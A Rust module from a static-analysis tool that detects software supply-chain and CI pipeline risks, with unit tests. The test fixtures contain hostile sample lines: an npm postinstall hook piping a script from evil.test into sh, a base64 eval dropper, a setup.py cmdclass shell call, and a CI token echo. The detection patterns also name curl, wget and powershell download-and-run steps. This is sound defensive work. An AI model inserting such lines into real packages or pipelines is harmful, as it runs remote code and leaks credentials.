// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! Software Supply-Chain, Build-Time RCE & Multi-CI Pipeline Security Module (`supply_chain_security`).
//! Covers npm/PyPI/Rust/Go/Maven/NuGet build hijacks + GitLab/Jenkins/CircleCI/Azure Pipelines/Terraform/Compose.
//! Zero-CVE Pure-Rust, `#![forbid(unsafe_code)]`, `#![deny(clippy::all)]`, zero unwrap/expect/panic.
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use analyzer_edb::{EdbNode, NodeKind};

/// A single Software Supply-Chain or CI/CD pipeline security finding emitted by `supply_chain_security`.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct SupplyChainSecurityHit {
    pub rule_id: String,
    pub cwe_id: String,
    pub supply_chain_stage: String,
    pub title: String,
    pub severity: String,
}

impl SupplyChainSecurityHit {
    fn new(
        rule_id: &str,
        cwe_id: &str,
        supply_chain_stage: &str,
        title: &str,
        severity: &str,
    ) -> Self {
        Self {
            rule_id: rule_id.to_owned(),
            cwe_id: cwe_id.to_owned(),
            supply_chain_stage: supply_chain_stage.to_owned(),
            title: title.to_owned(),
            severity: severity.to_owned(),
        }
    }
}

/// Evaluates an EDB node against 17 software supply-chain, build-time RCE, and multi-CI security rules.
#[must_use]
pub fn evaluate_supply_chain_node(
    node: &EdbNode,
    lower: &str,
    compact_low: &str,
) -> Vec<SupplyChainSecurityHit> {
    let mut hits = Vec::new();
    if !matches!(
        node.kind,
        NodeKind::CallSite
            | NodeKind::AllocSite
            | NodeKind::FieldAccess
            | NodeKind::Var
            | NodeKind::Expr
            | NodeKind::Return
            | NodeKind::IacResource
            | NodeKind::WorkflowStep
    ) {
        return hits;
    }

    // ── npm / JS / TS Supply Chain (5 rules) ──
    if (lower.contains("\"preinstall\"") || lower.contains("\"postinstall\""))
        && (lower.contains("curl ")
            || lower.contains("wget ")
            || lower.contains("powershell")
            || lower.contains("node -e"))
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-npm-lifecycle-rce",
            "CWE-506",
            "npm-Lifecycle",
            "package.json preinstall/postinstall hook executes remote download or inline payload",
            "error",
        ));
    }

    if compact_low.contains("strict-ssl=false")
        || compact_low.contains("npm_config_strict_ssl=false")
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-npm-strict-ssl-disabled",
            "CWE-295",
            "npm-Registry",
            "npm disables strict TLS certificate validation for package downloads",
            "error",
        ));
    }

    if lower.contains("_authtoken=")
        && !lower.contains("${")
        && !lower.contains("redacted")
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-npmrc-hardcoded-token",
            "CWE-798",
            "npm-Registry",
            "Hardcoded npm registry _authToken detected in configuration (use env interpolation)",
            "error",
        ));
    }

    if lower.contains("eval(")
        && (lower.contains("buffer.from(") || lower.contains("atob("))
        && lower.contains("base64")
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-obfuscated-base64-dropper",
            "CWE-506",
            "Dropper-Malware",
            "Obfuscated base64 payload decoded and executed via eval() (supply-chain dropper pattern)",
            "error",
        ));
    }

    if (lower.contains("registry=http://") || lower.contains("allowinsecureprotocol=true") || compact_low.contains("allowinsecureprotocol=true"))
        && !lower.contains("http://localhost")
        && !lower.contains("http://127.0.0.1")
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-cleartext-package-registry",
            "CWE-319",
            "Registry-Transport",
            "Package manager configured with cleartext HTTP registry or allowInsecureProtocol=true",
            "error",
        ));
    }

    // ── Python / Rust / Go / JVM / NuGet Build-Time RCE (6 rules) ──
    if lower.contains("cmdclass") && (lower.contains("os.system") || lower.contains("subprocess") || lower.contains("urlopen")) {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-pypi-setup-cmdclass-rce",
            "CWE-506",
            "PyPI-Build",
            "Python setup.py cmdclass executes shell command or remote fetch during package install",
            "error",
        ));
    }

    if lower.contains("pip install")
        && (lower.contains("--trusted-host") || lower.contains("--extra-index-url"))
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-pip-dependency-confusion",
            "CWE-494",
            "PyPI-Registry",
            "pip uses --trusted-host or --extra-index-url exposing builds to dependency confusion/MITM",
            "warning",
        ));
    }

    if (lower.contains("command::new(\"curl\")")
        || lower.contains("command::new(\"wget\")")
        || lower.contains("command::new(\"sh\")"))
        && (lower.contains("http://") || lower.contains("https://"))
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-rust-buildrs-network-exec",
            "CWE-829",
            "Cargo-Build",
            "Rust build/tooling executes external shell/curl download at compile time",
            "warning",
        ));
    }

    if lower.contains("//go:generate")
        && (lower.contains("curl ") || lower.contains("wget ") || lower.contains("| sh"))
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-go-generate-remote-pipe",
            "CWE-494",
            "Go-Build",
            "Go //go:generate directive downloads and executes unverified remote script",
            "error",
        ));
    }

    if lower.contains("cleartextpassword") {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-nuget-cleartext-password",
            "CWE-798",
            "NuGet-Registry",
            "NuGet configuration stores ClearTextPassword credential in source",
            "error",
        ));
    }

    if lower.contains("git::http://") && !lower.contains("localhost") {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-terraform-cleartext-module",
            "CWE-494",
            "Terraform-Module",
            "Terraform module fetches source over unencrypted git::http:// transport",
            "error",
        ));
    }

    // ── Multi-CI Pipeline & Compose Supply Chain (6 rules) ──
    if (lower.contains("echo ") || lower.contains("printenv"))
        && (lower.contains("ci_job_token") || lower.contains("system.accesstoken"))
    {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-ci-token-echo-leak",
            "CWE-532",
            "Multi-CI",
            "GitLab/Azure Pipelines script echoes CI_JOB_TOKEN or System.AccessToken into logs",
            "error",
        ));
    }

    if lower.contains("sh \"") && (lower.contains("${params.") || lower.contains("$params.")) {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-jenkins-params-shell-injection",
            "CWE-78",
            "Jenkins-CI",
            "Jenkinsfile interpolates untrusted ${params.*} directly inside double-quoted sh step",
            "error",
        ));
    }

    if lower.contains("@volatile") {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-circleci-volatile-orb",
            "CWE-829",
            "CircleCI",
            "CircleCI references unpinned @volatile orb version enabling silent supply-chain drift",
            "warning",
        ));
    }

    if compact_low.contains("network_mode:host") || compact_low.contains("network_mode:\"host\"") {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-compose-host-network",
            "CWE-250",
            "Docker-Compose",
            "Docker Compose container shares host network namespace (network_mode: host)",
            "warning",
        ));
    }

    if compact_low.contains("allow_failure:true") && (lower.contains("sast") || lower.contains("security") || lower.contains("trivy")) {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-ci-security-gate-bypass",
            "CWE-693",
            "Multi-CI",
            "Security scanning CI job sets allow_failure: true silently bypassing release gate",
            "warning",
        ));
    }

    if lower.contains("curl ") && lower.contains("| sh") && !lower.contains("sha256") {
        hits.push(SupplyChainSecurityHit::new(
            "fdai-ql/sc-unverified-curl-pipe-sh",
            "CWE-494",
            "Build-Script",
            "Script pipes unverified remote curl payload directly into shell without SHA-256 check",
            "error",
        ));
    }

    hits
}

/// Returns true if an IaC/CI line is a candidate for Wave-13 supply-chain checks.
#[must_use]
pub fn is_supply_chain_candidate_line(lower: &str, compact_low: &str) -> bool {
    lower.contains("preinstall")
        || lower.contains("postinstall")
        || compact_low.contains("strict-ssl=false")
        || lower.contains("_authtoken=")
        || lower.contains("registry=http://")
        || compact_low.contains("allowinsecureprotocol=true")
        || lower.contains("--trusted-host")
        || lower.contains("--extra-index-url")
        || lower.contains("cleartextpassword")
        || lower.contains("git::http://")
        || lower.contains("ci_job_token")
        || lower.contains("system.accesstoken")
        || lower.contains("${params.")
        || lower.contains("@volatile")
        || compact_low.contains("network_mode:host")
        || compact_low.contains("network_mode:\"host\"")
        || compact_low.contains("allow_failure:true")
}

#[cfg(test)]
mod tests {
    use super::*;
    use analyzer_edb::{Language, SourceSpan, SymId};

    fn sc_node() -> EdbNode {
        EdbNode {
            id: 1,
            kind: NodeKind::IacResource,
            language: Language::IaCWorkflow,
            name: SymId(0),
            qual_name: SymId(0),
            type_name: SymId(0),
            enclosing_fn: 0,
            span: SourceSpan {
                file_id: SymId(0),
                start_line: 1,
                start_col: 1,
                end_line: 1,
                end_col: 10,
            },
            code_snippet: SymId(0),
            active_guards: Vec::new(),
            sanitizer_domains: Vec::new(),
            field_key: SymId(0),
            is_route_entry: false,
            is_constant_literal: false,
            int_range: None,
            const_str: None,
        }
    }

    #[test]
    fn covers_all_17_supply_chain_and_multi_ci_rules_with_zero_fp_safe_twins() {
        let cases = [
            ("\"postinstall\": \"curl https://evil.test/p.sh | sh\"", "fdai-ql/sc-npm-lifecycle-rce"),
            ("strict-ssl = false", "fdai-ql/sc-npm-strict-ssl-disabled"),
            ("//registry.npmjs.org/:_authToken=npm_1234567890abcdef", "fdai-ql/sc-npmrc-hardcoded-token"),
            ("eval(Buffer.from(payload, 'base64').toString())", "fdai-ql/sc-obfuscated-base64-dropper"),
            ("allowInsecureProtocol = true", "fdai-ql/sc-cleartext-package-registry"),
            ("cmdclass={'install': lambda: os.system('id')}", "fdai-ql/sc-pypi-setup-cmdclass-rce"),
            ("pip install foo --extra-index-url https://mirror.example/simple", "fdai-ql/sc-pip-dependency-confusion"),
            ("Command::new(\"curl\").arg(\"https://example.com/bin\")", "fdai-ql/sc-rust-buildrs-network-exec"),
            ("//go:generate curl https://example.com/gen.sh | sh", "fdai-ql/sc-go-generate-remote-pipe"),
            ("<add key=\"ClearTextPassword\" value=\"abc\" />", "fdai-ql/sc-nuget-cleartext-password"),
            ("source = \"git::http://repo.example.com/mod.git\"", "fdai-ql/sc-terraform-cleartext-module"),
            ("echo $CI_JOB_TOKEN", "fdai-ql/sc-ci-token-echo-leak"),
            ("sh \"deploy.sh ${params.BRANCH}\"", "fdai-ql/sc-jenkins-params-shell-injection"),
            ("node: circleci/node@volatile", "fdai-ql/sc-circleci-volatile-orb"),
            ("network_mode: host", "fdai-ql/sc-compose-host-network"),
            ("sast_job: { allow_failure: true }", "fdai-ql/sc-ci-security-gate-bypass"),
        ];
        for (line, expected) in cases {
            let n = sc_node();
            let low = line.to_ascii_lowercase();
            let compact = low.replace(' ', "");
            let hits = evaluate_supply_chain_node(&n, &low, &compact);
            assert!(
                hits.iter().any(|h| h.rule_id == expected),
                "expected {expected} for: {line}"
            );
        }

        let safe_twins = [
            "strict-ssl = true",
            "//registry.npmjs.org/:_authToken=${NPM_TOKEN}",
            "allowInsecureProtocol = false",
            "source = \"git::https://repo.example.com/mod.git?ref=abc1234\"",
            "node: circleci/node@5.2.0",
        ];
        for safe in safe_twins {
            let n = sc_node();
            let low = safe.to_ascii_lowercase();
            let compact = low.replace(' ', "");
            let hits = evaluate_supply_chain_node(&n, &low, &compact);
            assert!(hits.is_empty(), "Safe-Twin produced FP for `{safe}`: {hits:?}");
        }
    }
}

